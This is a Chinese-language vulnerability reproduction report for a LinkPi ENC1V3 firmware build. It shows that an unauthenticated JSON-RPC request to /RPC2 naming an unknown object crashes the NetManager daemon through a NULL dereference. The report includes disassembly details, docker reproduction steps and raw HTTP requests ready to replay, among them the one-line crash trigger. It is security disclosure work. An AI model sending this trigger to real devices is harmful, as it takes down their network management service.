# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi ENC1V3 20260930 JSON-RPC daemon 空指针解引用（`/RPC2` 未认证请求未知对象 → `/link/bin/NetManager` SIGSEGV，管理面 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V3（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:f614d7a61e5ced506a16140f7f0b6e3fea299d997d47047b264a486a6543fc26`）
- 组件：`/link/bin/NetManager`（ARM32 Qt/自研 `JsonRPCServer`，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - `/usr/lib/libLinkBase.so.1.0.0` 的 `JsonRPCServer::call(QString, QList<QVariant>)`（ENC1V3 地址 `0x2e054`）在 method 名的 object 找不到时（`0x2eb14` `cmn r4,#16` → `0x2eb18` `movne r3,#0` / `0x2eb20` `strne r3,[r4,#0x10]` / `0x2eb24` `str r3,[sp,#0x90]` → `0x2eb28` `b 0x2e260`）把 NULL QObject* 作为查找结果；随后 `0x2e260` `ldr r0,[sp,#0x90]`（= NULL）→ `0x2e264` `ldr r3,[r0]` 对空指针解引用 → SIGSEGV。
  - nginx `/RPC2` 暴露在 80 端口且不做鉴权（`/RPC*` 反代规则见 `/usr/nginx/conf/web.conf`：`location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }`）。
  - 与 `VULN-jsonrpc-null-deref-dos`（ENC1V3 上打 `/RPC6` → `/link/bin/Monitor`，同一个 `libLinkBase` 缺陷的另一条入口）是同一缺陷的 NetManager 入口；本条登记 `/RPC2` → NetManager。
- 触发：未认证 `POST /RPC2`，JSON-RPC method 为未登记的 object 前缀（本次 `rpcz_70b858bd.no_such_method`）→ `/link/bin/NetManager` 崩溃；之后请求返回 502。
- 可观察现象（实测）：
  - 基线：`POST /RPC2` `net.getState` → 200 JSON-RPC result（3424 字节，`"gw": "eth0"` 等；NetManager 注册了 `net` 对象，daemon 存活）。
  - 对照：`POST /RPC2` `net.no_such_function_zz`（已知 object + 未知 function）→ 200 `{"result": null}`（不崩）。
  - 触发：`POST /RPC2` `rpcz_70b858bd.no_such_method` → 502 Bad Gateway；再次 `net.getState` 仍 502（daemon 已崩，容器内没有 app.sh 守护循环）。
  - 对照：触发前后 `GET /dashboard.php` 均 302 `/login.php`（nginx + php-fpm 不受影响）。
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（80 帧，sha256 `13d73274f5ed102f2167e7f0c8a556bdaabab6a6872976c40cc79d0347123271`）、`poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H）

## 2. 前置条件与边界

- 前置条件：目标 daemon 必须处于运行状态（真机由 `init.sh` 拉起；出厂默认运行 NetManager）。
- 本实验容器内：镜像只起 php-fpm 与 nginx，用 `docker exec` 按固件方式启动 NetManager（`. /etc/profile; /qemu-arm-static /link/bin/NetManager`）；镜像未改。
- 与既有条目的关系（如实）：ENC1V3 交付里已有 `VULN-jsonrpc-null-deref-dos`（`/RPC6` → Monitor，基线 `remote.getState`）。两条是同一 `libLinkBase.so.1.0.0` `JsonRPCServer::call` 空指针缺陷在不同 daemon 上的入口：本条走 `/RPC2` → NetManager（`net` 对象）。与同机的 `VULN-netmanager-rpc-cmd-injection`（`net.update` 写 gw → `app.sh` 命令注入）也不同根因。
- 不覆盖：其他 RPC 后端（`/RPC`→6001 Encoder、`/RPC3`→6003 PortCtrl、`/RPC4`→6004 mqtt、`/RPC5`→7010 PTZ、`/RPC7`→7030 OLED、`/RPC8`→7040 Logger、`/RPC9`→7050）未逐个测；真机 `app.sh` 的 `start_monitor` 循环每 3 秒拉起默认程序（含 NetManager）造成的约 3 秒恢复窗口未实测。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v3-20260930.zip`（234,659,129 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-enc1v3-20260930.zip`，
  Last-Modified 2026-10-29）
  - zip sha256：`6e3064bc6703906a7b05ccb0c015be317ac00727619eec62a0bb0eef431e41ef`
  - `rootfs.ext4`（Android sparse ext4，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`38f0d85beb94cf2cc6aa587765c17c1dd467260d615c5212ccd71fd65ed069d9`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`baa446aa4101b861e0fd29956d6626807d916cd3382538c5814c789cea93747d`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 20260930 的 UBIFS rootfs **逐字节一致**；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`；
    `/link/shell` 仅 `init/chip.sh` 不同（SS524V100 硬件初始化）；
    `/link/bin/NetManager` 与 `/usr/lib/libLinkBase.so.1.0.0`（`JsonRPCServer::call` 0x2e054）随该机型 rootfs 提供。
- **镜像**：`linkpi-enc1v3:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:f614d7a61e5ced506a16140f7f0b6e3fea299d997d47047b264a486a6543fc26`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager（等价于真机 `init.sh` 的 `/link/bin/NetManager &`）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v3_20260930 linkpi-enc1v3:20260930
PORT=$(docker port linkpi_enc1v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc1v3_20260930 /hostbin/busybox sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 POST /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 6 | `POST /RPC2` | 200 | 3424 |
| 20 | `POST /RPC2` | 200 | 58 |
| 33 | `GET /dashboard.php` | 302 | 0 |
| 46 | `POST /RPC2` | 502 | 157 |
| 60 | `POST /RPC2` | 502 | 157 |
| 73 | `GET /dashboard.php` | 302 | 0 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1123aeb9055564eecc75562d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
                "mac": "",
                "mask": "",
                "rx": 0,
                "tx": 0,
…
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1123aeb9055564eecc75562d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1123aeb9055564eecc75562d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=fd2160b4c0d6d6026fea44e1aef612f9; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_70b858bd.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call` 空指针崩溃（0x2e260 `ldr r3,[r0]`））

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1123aeb9055564eecc75562d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_70b858bd.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-1123aeb9055564eecc75562d
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-1123aeb9055564eecc75562d
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=6435c9efc3ccfda2e24a3c641a710714; path=/
Location: /login.php
```

## 5. 判定依据（证据）

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `13d73274f5ed102f2167e7f0c8a556bdaabab6a6872976c40cc79d0347123271`
- nonce：`RV-1123aeb9055564eecc75562d`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58012`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `baseline: POST /RPC2 net.getState -> HTTP 200 JSON-RPC result (daemon alive): HTTP 200 body[:100]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": {\n        "gw": "eth0",\n        "interface": {\n  '` |
| PASS | `control: POST /RPC2 net.no_such_function_zz -> HTTP 200 JSON-RPC result (known object, no crash): HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `trigger: POST /RPC2 method rpcz_70b858bd.no_such_method -> backend gone (HTTP 502): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `verify: repeat net.getState after trigger -> still 502 (daemon crashed): HTTP 502 body[:100]='<html>\r\n<head><title>502 Bad Gateway</title></head>\r\n<body>\r\n<center><h1>502 Bad Gateway</h1></cente'` |
| PASS | `control: GET /dashboard.php after trigger -> still 302 (web tier unaffected): HTTP 302 Location='/login.php'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器内进程崩溃与 502 的对应关系可由 PoC 的触发/复检两次 502 与 `net.no_such_function_zz` 对照（同为 200）区分。

## 6. 对照与判定标准

见 §5 检查项表：对照组（已知 object + 未知 function 200 不崩；`/dashboard.php` 302 会话门；触发前基线 200）
+ 触发（502）+ 复检仍 502（daemon 没有自行恢复）+ Web 层不受影响（302）。HTTP 200 不单独作为成功依据：
基线 200 需有 `"result"` 业务体，崩溃判据是触发后的 502 与基线对照。

## 7. 没测 / 未成功的部分（如实边界）

- 真机 `app.sh` 守护循环（约 3 秒拉起）造成的恢复窗口未实测。
- 其他 RPC 后端（`/RPC`、`/RPC3`–`/RPC5`、`/RPC7`–`/RPC9`）未逐个触发。
- **扩展检索**：本轮是多条目补录轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同源交付：`/Users/xuan/SEC/chat/linkpi_dp01_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`（ARM32，同 `libLinkBase` 0x2e054/0x2e260 口径）
- 同源交付（aarch64）：`/Users/xuan/SEC/chat/linkpi_enc2v2_ss528_20260930/REPORT-VULN-jsonrpc-null-deref-netmanager-dos.md`
- 本机 Monitor 入口同缺陷：`REPORT-VULN-jsonrpc-null-deref-dos.md`（`/RPC6`）
- 固件内文件：`/usr/lib/libLinkBase.so.1.0.0`（`JsonRPCServer::call` 0x2e054）、`/usr/nginx/conf/web.conf`（`/RPC2` → 127.0.0.1:6002）、`/link/bin/NetManager`
